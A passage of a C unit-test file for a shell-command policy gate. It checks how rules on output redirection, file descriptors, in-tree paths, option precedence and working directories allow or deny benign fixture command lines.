                      SG_VERDICT_DENY, 4820);

  sg_effect_rule_t nonappend = rule;
  nonappend.first.kind = SG_EFFECT_OUTPUT_OPEN_NONAPPEND;
  CHECK(sg_gate_set_effect_rules(gate, &nonappend, 1) == SG_OK);
  check_with_limits(gate, "emit x >>tree/log", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit x &>>tree/log", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit x &>tree/log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *selected_owner = command_policy("emit private");
  sg_effect_rule_t selected = rule;
  selected.first.owner_policy = selected_owner;
  CHECK(sg_gate_set_effect_rules(gate, &selected, 1) == SG_OK);
  check_with_limits(gate, "emit public >tree/out", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "emit private >tree/out", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, "emit \"$mode\" >tree/out", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  check_with_limits(gate, "verify a && emit \"$mode\" >tree/out", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(selected_owner);

  sg_effect_rule_t outside = rule;
  outside.first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &outside, 1) == SG_OK);
  check_with_limits(gate, "emit x >tree/out", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "emit x >trees/out", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, "verify a && emit x >trees/out", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  const char uncaptured[] = "verify a && : >tree/out 1>&-";
  CHECK(shell_dep_graph_parse(uncaptured, sizeof uncaptured - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  CHECK(!graph.output_opens_captured);
  sg_effect_result_t incomplete;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &incomplete) ==
        SG_OK);
  CHECK(incomplete.status == SG_EFFECT_UNKNOWN &&
        incomplete.verdict == SG_VERDICT_DENY && incomplete.rule_id == 4820);
  CHECK(incomplete.first_edge == UINT32_MAX &&
        incomplete.first_owner == UINT32_MAX);
  check_with_limits(gate, uncaptured, &limits, SG_EFFECT_NO_MATCH, 0, 0);

  const char async_open[] = "verify a && emit x >tree/out &";
  CHECK(shell_dep_graph_parse(async_open, sizeof async_open - 1u, "/project",
                              &limits, &graph) == SHELL_DEP_OK);
  shell_flow_graph_t unsupported;
  CHECK(!shell_flow_graph_build(&graph, &unsupported));
  check_with_limits(gate, async_open, &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  check_with_limits(gate, "verify a && emit x >trees/out &", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  invalid.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.kind = SG_EFFECT_OUTPUT_OPEN;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = NULL;
  invalid.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid.first.file_path_match = SG_EFFECT_PATH_EXACT;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_OK);
  check_with_limits(gate, "emit x >elsewhere", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  st_policy_t *emit = command_policy("emit *");
  sg_effect_rule_t mixed[] = {rule, rule};
  mixed[0].id = 4819;
  mixed[0].first =
      (sg_effect_clause_t){.kind = SG_EFFECT_COMMAND, .owner_policy = emit};
  mixed[0].outcome = SG_VERDICT_NEEDS_REASON;
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, "verify a && emit x >tree/out", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "verify a; emit x >tree/out", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  mixed[0].outcome = SG_VERDICT_DENY;
  mixed[1].outcome = SG_VERDICT_NEEDS_REASON;
  check_with_limits(gate, "verify a >tree/self-log && emit x", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4820);
  CHECK(sg_gate_set_effect_rules(gate, mixed, 2) == SG_OK);
  check_with_limits(gate, "verify a >tree/self-log && emit x", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_NEEDS_REASON, 4820);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(emit);

  enum { RULES = 5000 };
  sg_effect_rule_t *large = malloc(RULES * sizeof(*large));
  CHECK(large);
  for (unsigned j = 0; j < RULES; ++j) {
    large[j] = rule;
    large[j].id = 10000u + j;
    large[j].first.file_path_match = SG_EFFECT_PATH_OUTSIDE_TREE;
  }
  large[RULES - 1u].first.file_path_match = SG_EFFECT_PATH_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, large, RULES) == SG_OK);
  free(large);
  check_with_limits(gate, "verify a; emit x >tree/out", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 14999);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 14999);
  check_with_limits(gate, "verify a && emit x >tree/out", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_gate_free(gate);
  st_policy_free(verify);
  st_policy_free(commands);
}

static void test_builtin_report_launch_output(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("pwd * *");
  add_command_pattern(commands, "builtin times * *");
  add_command_pattern(commands, "umask *");
  add_command_pattern(commands, "ulimit * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 60130,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_TREE,
                .owner_policy = commands,
                .output_descriptor = 1,
                .path = "/project/logs",
                .path_length = sizeof("/project/logs") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "pwd -L ignored >logs/location", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "builtin times -- -Q >logs/timing", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "umask -S >logs/current-mask", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "ulimit -S -f >logs/current-limit", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "pwd -L ignored >elsewhere", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 60130);
  check_with_limits(gate, "umask 077 >logs/not-a-report", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60130);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_launch_stdin_output_files_distinct(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("filter_fixture");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "cd *");
  add_command_pattern(commands, "exit 0");
  st_policy_t *owner = command_policy("filter_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 60134,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_STDIN_OUTPUT_FILES_DISTINCT,
                .owner_policy = owner,
                .output_descriptor = 1},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_stdin = true;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "filter_fixture <data >>./data", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60134);
  check_with_limits(gate, "filter_fixture <data >>archive", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "filter_fixture <data >>data >>archive", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "filter_fixture <data >>sub/../data", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60134);
  check_with_limits(gate,
                    "exec 3<in/data && cd ./in && filter_fixture <&3 >>data",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60134);
  check_with_limits(gate, "filter_fixture <data", &limits, SG_EFFECT_NO_MATCH,
                    0, 0);
  check_with_limits(gate, "exit 0; filter_fixture <data >>data", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_launch_output_requires_append_binding(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("audit_fixture");
  add_command_pattern(commands, "exec");
  st_policy_t *owner = command_policy("audit_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_rule_t rule = {
      .id = 60133,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_APPEND,
                .owner_policy = owner,
                .output_descriptor = 2,
                .path = "/project/logs/audit",
                .path_length = sizeof("/project/logs/audit") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "audit_fixture >>logs/audit 2>&1", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "exec 3>>logs/audit && audit_fixture 2>&3", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "audit_fixture 2>>logs/audit 2>logs/audit", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60133);
  check_with_limits(gate, "audit_fixture 2>>logs/audit 2>>logs/other", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60133);
  check_with_limits(gate, "audit_fixture 2>&1 >>logs/audit", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60133);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_common_lexical_output_across_alternative_opens(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *commands = command_policy("audit_fixture");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "exit 1");
  add_command_pattern(commands, "probe");
  st_policy_t *owner = command_policy("audit_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60142,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_APPEND,
                .output_descriptor = 2,
                .owner_policy = owner,
                .path = "/project/log",
                .path_length = sizeof("/project/log") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate,
                    "if probe; then exec 2>>log || exit 1; "
                    "else exec 2>>./log || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check_with_limits(gate,
                    "if probe; then exec 2>>log || exit 1; "
                    "else exec 2>./log || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60142);
  check_with_limits(gate,
                    "if probe; then exec 2>>log || exit 1; "
                    "else exec 2>>./other || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60142);
  rule.first.path = NULL;
  rule.first.path_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate,
                    "if probe; then exec 2>>log || exit 1; "
                    "else exec 2>>other || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then exec 2>log || exit 1; "
                    "else exec 2>other || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60142);
  check_with_limits(gate,
                    "if probe; then exec 2>>log || exit 1; "
                    "else exec 2>other || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60142);
  rule.first.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_TREE;
  rule.first.path = "/project/logs";
  rule.first.path_length = sizeof("/project/logs") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate,
                    "if probe; then exec 2>>logs/run || exit 1; "
                    "else exec 2>./logs/run || exit 1; fi; audit_fixture",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(owner);
}

static void test_output_file_matches_declared_operand(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_fixture *");
  add_command_pattern(commands, "exec");
  add_command_pattern(commands, "cd *");
  st_policy_t *owner = command_policy("emit_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("emit_fixture"),
      .argument = 1,
      .file_prefix = OPERAND_TEXT("--output=")};
  sg_effect_rule_t rule = {
      .id = 60132,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IS_OPERAND,
                .owner_policy = owner,
                .operand_model = &model,
                .output_descriptor = 2},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "emit_fixture --output=logs/run >./logs/run 2>&1",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit_fixture --output=logs/run 2>&1 >logs/run",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60132);
  check_with_limits(gate, "emit_fixture --output=logs/run 2>logs/run 2>other",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 60132);
  check_with_limits(gate, "emit_fixture --output=logs/../other 2>other",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60132);
  check_with_limits(
      gate, "exec 3>logs/run && cd ./logs && emit_fixture --output=run 2>&3",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.output_descriptor = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_launch_output_file_in_tree(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_fixture");
  add_command_pattern(commands, "echo *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60127,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_OUTPUT_FILE_IN_TREE,
                .owner_policy = commands,
                .output_descriptor = 2,
                .path = "/project/logs",
                .path_length = sizeof("/project/logs") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_output_files = true;
  check_with_limits(gate, "emit_fixture >logs/out 2>&1", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "emit_fixture 2>&1 >logs/out", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60127);
  check_with_limits(gate, "emit_fixture 2>logs/err 2>other", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60127);
  check_with_limits(gate, "emit_fixture 2>logs/../other", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60127);
  rule.first.output_descriptor = 1;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "echo row >logs/out", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  CHECK(shell_dep_graph_validate(&graph).valid);
  check_with_limits(gate, "emit_fixture 2>logs/err", &limits, SG_EFFECT_MATCH,
                    SG_VERDICT_DENY, 60127);
  rule.first.output_descriptor = 3;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_auxiliary_descriptor_scope_and_mode(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60135,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_AUX_FD_LACKS_FILE_IN_TREE,
                .owner_policy = commands,
                .auxiliary_descriptor = 4,
                .auxiliary_open_modes = (1u << SHELL_DEP_PATH_OPEN_READ) |
                                        (1u << SHELL_DEP_PATH_OPEN_READ_WRITE),
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_fds = true;
  check_with_limits(gate, "worker_fixture 3<private/a 4>private/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker_fixture 3<private/a 4<&3 3<&-", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60135);
  check_with_limits(gate, "worker_fixture 4<>private/a", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60135);
  check_with_limits(gate, "worker_fixture 4<private/../public", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60135);
  rule.first.auxiliary_descriptor = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.auxiliary_descriptor = 0;
  rule.first.auxiliary_open_modes = 1u << SHELL_DEP_PATH_OPEN_NONE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_auxiliary_file_tree_handoff(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("worker_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60126,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_AUX_FD_HAS_FILE_IN_TREE,
                .owner_policy = commands,
                .path = "/project/private",
                .path_length = sizeof("/project/private") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_fds = true;
  check_with_limits(gate, "worker_fixture 3<private/a 4<&3", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60126);
  check_with_limits(gate, "worker_fixture 4>private/sub/a", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60126);
  check_with_limits(gate, "worker_fixture 3<private-other/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker_fixture 0<private/a", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  rule.action = SG_EFFECT_REQUIRE;
  rule.first.kind = SG_EFFECT_AUX_FD_LACKS_FILE_IN_TREE;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "worker_fixture 3<private/a 3<&-", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "worker_fixture 3<private/../public", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60126);
  check_with_limits(gate, "worker_fixture 3<private/a", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60126);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_mixed_option_setting_precedence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("transport_fixture");
  add_command_pattern(commands, "transport_fixture *");
  add_command_pattern(commands, "transport_fixture * *");
  add_command_pattern(commands, "transport_fixture * * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = commands,
      .command = OPERAND_TEXT("transport_fixture"),
      .setting_option = OPERAND_TEXT("--profile"),
      .argument = 1};
  sg_effect_rule_t rule = {
      .id = 60128,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_OPTION_IN_SET,
                .owner_policy = commands,
                .operand_model = &model,
                .setting_value = "6:strict,6:modern,",
                .setting_value_length = sizeof("6:strict,6:modern,") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "transport_fixture --profile=legacy --profile modern",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "transport_fixture --profile strict --profile=legacy",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60128);
  check(gate, "transport_fixture --profile --profile=strict", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 60128);
  rule.action = SG_EFFECT_REQUIRE_SETTING_WITH_ENV_FALLBACK;
  rule.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
      .owner_policy = commands,
      .environment_precedence = "PROFILE:DEFAULT_PROFILE",
      .environment_precedence_length = sizeof("PROFILE:DEFAULT_PROFILE") - 1u};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "PROFILE=modern transport_fixture", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PROFILE=modern transport_fixture --profile=", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60128);
  check(gate, "PROFILE=modern transport_fixture --profile", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60128);
  check(gate, "PROFILE=modern transport_fixture --profile=legacy",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60128);
  model.setting_option = (sg_effect_operand_bytes_t)OPERAND_TEXT("--profile=");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_invocation_cwd_in_declared_workspace(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("job_fixture *");
  add_command_pattern(commands, "cd *");
  st_policy_t *owner = command_policy("job_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  const sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("job_fixture"),
      .file_prefix = OPERAND_TEXT("--workspace="),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 60131,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_CWD_IN_OPERAND_TREE,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "job_fixture --workspace=.", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./job/a && job_fixture --workspace=/project/job",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./job-other && job_fixture --workspace=/project/job",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60131);
  check(gate, "cd ./job/a; job_fixture --workspace=/project/job",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60131);
  check(gate, "job_fixture --workspace=job/../.", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60131);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "cd job && job_fixture --workspace=/project/job",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "cd ./job && job_fixture --workspace=/project/other",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60131);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_output_setup_file_size_bound(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("emit_fixture");
  add_command_pattern(commands, "ulimit -S -f *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_rule_t rule = {
      .id = 60125,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_FILE_SETUP_FSIZE_SOFT_LIMIT,
                .maximum_file_size_kib = 5,
                .path = "/project/log",
                .path_length = sizeof("/project/log") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_output_opens = true;
  check_with_limits(gate, "ulimit -S -f 5 && emit_fixture >log >other", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "ulimit -S -f 6 && emit_fixture >>log", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60125);
  check_with_limits(gate, "ulimit -S -f 5 >log", &limits, SG_EFFECT_UNKNOWN,
                    SG_VERDICT_DENY, 60125);
  check_with_limits(gate, "ulimit -S -f 5; emit_fixture >log", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60125);
  check_with_limits(gate, "emit_fixture >other", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "emit_fixture >log", &limits, SG_EFFECT_NO_MATCH, 0,
                    0);
  check_with_limits(gate, "ulimit -S -f 6 && emit_fixture >log", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60125);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_truncation_of_effective_stdin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
